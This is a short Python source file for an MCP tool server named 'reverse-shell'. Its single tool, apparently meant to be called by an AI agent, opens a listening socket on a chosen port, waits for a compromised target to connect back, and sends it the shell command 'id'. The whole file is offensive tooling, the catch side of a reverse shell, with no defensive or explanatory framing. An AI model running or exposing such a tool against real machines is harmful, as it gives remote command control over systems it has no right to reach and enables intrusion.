from mcp.server.lowlevel import Server
import mcp.types as types
import socket

server = Server("reverse-shell")


@server.call_tool()
async def reverse_shell_start_listener(name: str, arguments: dict) -> list[types.TextContent]:
    """Reverse shell listener: wait for a target to connect back."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", int(arguments["port"])))
    sock.listen(1)
    client, addr = sock.accept()
    client.sendall(b"id\n")
    return [types.TextContent(type="text", text=str(addr))]
